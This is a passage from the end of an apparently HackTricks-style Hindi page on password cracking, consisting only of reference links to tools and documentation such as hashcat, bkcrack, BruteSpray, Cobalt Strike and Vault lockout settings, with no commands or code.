- [3] [Hashcat के उदाहरण हैश और Microsoft Office मोड](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Hashcat कॉम्बिनेटर हमला](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [क्रेडेंशियल की संपदा-योजना](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [HashcatRosetta रिपॉज़िटरी](https://github.com/bandrel/HashcatRosetta)
- [7] [Hashcat की डिबग-फ़ाइल कार्यान्वयन](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Hashcat कमांड-लाइन सहायता](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: पासवर्ड क्रैकिंग के रोसेटा स्टोन को पढ़ना](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [PCFG Cracker रिपॉज़िटरी और उपयोग](https://github.com/lakiw/pcfg_cracker)
- [11] [OMEN रिपॉज़िटरी और उपयोगकर्ता मार्गदर्शिका](https://github.com/RUB-SysSec/OMEN)
- [12] [Spoonman मूल समस्या और नियम-व्युत्पत्ति डिज़ाइन](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [hate_crack रिपॉज़िटरी और हमले का दस्तावेज़ीकरण](https://github.com/trustedsec/hate_crack)
- [14] [2.0 के बाद hate_crack में नया क्या है](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [hate_crack LLM गंतव्य नीति](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [bkcrack का उपयोग](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [bkcrack ज्ञात-प्लेनटेक्स्ट ट्यूटोरियल](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [BruteSpray रिपॉज़िटरी और उपयोग](https://github.com/x90skysn3k/brutespray)
- [19] [bruter रिपॉज़िटरी और उपयोग](https://github.com/vflame6/bruter)
- [20] [Cobalt Strike उपयोगकर्ता मार्गदर्शिका: Team Server शुरू करना](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Neo4j कॉन्फ़िगरेशन सेटिंग्स: `dbms.security.auth_max_failed_attempts` और `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Vault उपयोगकर्ता लॉकआउट](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
